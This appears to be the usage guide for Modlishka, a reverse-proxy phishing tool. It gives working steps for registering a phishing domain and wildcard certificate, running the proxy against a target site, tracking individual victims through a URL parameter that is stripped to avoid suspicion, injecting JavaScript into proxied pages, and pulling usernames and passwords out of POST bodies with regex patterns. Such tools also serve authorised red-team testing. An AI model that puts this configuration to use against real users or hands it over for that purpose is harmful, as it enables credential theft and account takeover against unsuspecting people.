# How to Use

## 1. Prerequisites

To run a campaign you will need:

- A registered domain name
- A wildcard SSL certificate

These are optional if testing locally without TLS. You can use `loopback.modlishka.io` which resolves to 127.0.0.1.

### Register a Domain

The domain should point to the IP where Modlishka is running:
- Add an **A** record with the server IP
- Add a wildcard **CNAME** record (`*`) pointing to the same IP

All subdomains must resolve to the same IP address.

**Supported domain schemes:**

- **One to One**: `victim.cc` targeting `victim.com`
- **Nested**: `victim.com.yourphish.host`

### SSL Certificate

Modlishka requires a wildcard certificate for your phishing domain. Options:

1. **LetsEncrypt** with [acme.sh](https://github.com/Neilpang/acme.sh)
2. **Registrar-provided** certificate
3. **Self-signed** (for testing) using the autocert plugin

Convert certificates to JSON-compatible format:
```bash
awk '{printf "%s\\n", $0}' file
```

For the autocert plugin (testing only):
```bash
openssl genrsa -out MyRootCA.key 2048
openssl req -x509 -new -nodes -key MyRootCA.key -sha256 -days 1024 -out MyRootCA.pem
```

Edit `plugin/autocert.go` with the certificate contents and rebuild.

## 2. Using the Tool

### Command Line

Basic HTTP proxy (no TLS):
```bash
sudo ./dist/proxy -target https://target.com -proxyDomain loopback.modlishka.io -listeningPortHTTP 80
```

### Configuration File (Recommended)

```bash
sudo ./dist/proxy -config your.config.json
```

### Example Configuration

```json
{
  "proxyDomain": "loopback.modlishka.io",
  "listeningAddress": "127.0.0.1",
  "listeningPortHTTP": 80,
  "listeningPortHTTPS": 443,
  "target": "target.com",
  "targetResources": "",
  "rules": "",
  "jsRules": "",
  "terminateTriggers": "",
  "terminateRedirectUrl": "",
  "trackingCookie": "id",
  "trackingParam": "id",
  "forceHTTPS": false,
  "forceHTTP": false,
  "allowSecureCookies": false,
  "dynamicMode": false,
  "disableDynamicSubdomains": false,
  "debug": true,
  "logPostOnly": false,
  "disableSecurity": false,
  "log": "requests.log",
  "plugins": "all",
  "cert": "",
  "certKey": "",
  "certPool": ""
}
```

## 3. Command Line Parameters

### Certificate Options

| Parameter | Description |
|-----------|-------------|
| `-cert` | Base64 encoded TLS certificate |
| `-certKey` | Base64 encoded TLS certificate key |
| `-certPool` | Base64 encoded CA certificate |

### Core Options

| Parameter | Description |
|-----------|-------------|
| `-config` | Path to JSON configuration file |
| `-target` | Target domain (e.g., `target.com`) |
| `-proxyDomain` | Your phishing domain (e.g., `phish.com`) |
| `-proxyAddress` | Upstream proxy (socks/http/https), e.g., `http://127.0.0.1:8080` |

### Network Options

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-listeningAddress` | `127.0.0.1` | Interface to listen on. Use `0.0.0.0` for all interfaces |
| `-listeningPortHTTP` | `80` | HTTP listening port |
| `-listeningPortHTTPS` | `443` | HTTPS listening port |

### Traffic Options

| Parameter | Description |
|-----------|-------------|
| `-forceHTTPS` | Proxy HTTPS only, rewrite all URLs to https |
| `-forceHTTP` | Proxy HTTP only, strip all TLS |
| `-allowSecureCookies` | Allow Secure cookies (needed when using HTTPS with SameSite=None) |

### Domain Translation Options

| Parameter | Description |
|-----------|-------------|
| `-targetRes` | Comma-separated list of additional subdomains to proxy |
| `-ignoreTranslateDomains` | Comma-separated list of domains to never translate |
| `-disableDynamicSubdomains` | Translate URL domains to proxy domain |
| `-staticLocations` | Comma-separated FQDNs in Location headers to preserve |
| `-pathHostRules` | Path-to-domain mappings, e.g., `/path/:example.com,/path2:other.com` |

### Content Modification Options

| Parameter | Description |
|-----------|-------------|
| `-rules` | String replacements: `base64(old):base64(new),base64(old2):base64(new2)` |
| `-jsRules` | JS injection: `pattern:base64(js_payload)` |

### Session Options

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-trackingCookie` | `id` | Cookie name for victim tracking |
| `-trackingParam` | `id` | URL parameter for victim tracking |
| `-terminateTriggers` | | URLs that trigger session termination |
| `-terminateUrl` | | Redirect URL after session termination |

### Logging Options

| Parameter | Description |
|-----------|-------------|
| `-log` | File path for request logging |
| `-postOnly` | Log only POST requests |
| `-debug` | Print detailed debug information |

### Plugin Options

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-plugins` | `all` | Comma-separated list of enabled plugins |
| `-controlURL` | `SayHello2Modlishka` | Control panel URL path |
| `-controlCreds` | | Control panel credentials (`user:pass`) |
| `-credParams` | | Credential regex patterns: `base64(user_regex),base64(pass_regex)` |

### Security Options

| Parameter | Description |
|-----------|-------------|
| `-disableSecurity` | Disable anti-SSRF and other security features (not recommended) |
| `-dynamicMode` | Enable dynamic mode for Client Domain Hooking |

## 4. Tracking Victims

Use the tracking parameter in your phishing URLs:

```
https://loopback.modlishka.io/?id=victim123
```

The `id` parameter is stripped after the first request to avoid suspicion. Credentials will be logged with this identifier.

## 5. Credential Extraction

The `-credParams` parameter accepts base64-encoded regex patterns to extract credentials from POST bodies.

Example POST body:
```
param1=test&password=secret&username=john
```

Patterns:
- Password: `password=([^\W]+)&`
- Username: `username=([^\W]+)`

Base64 encode both and pass as: `-credParams "base64(password_regex),base64(username_regex)"`
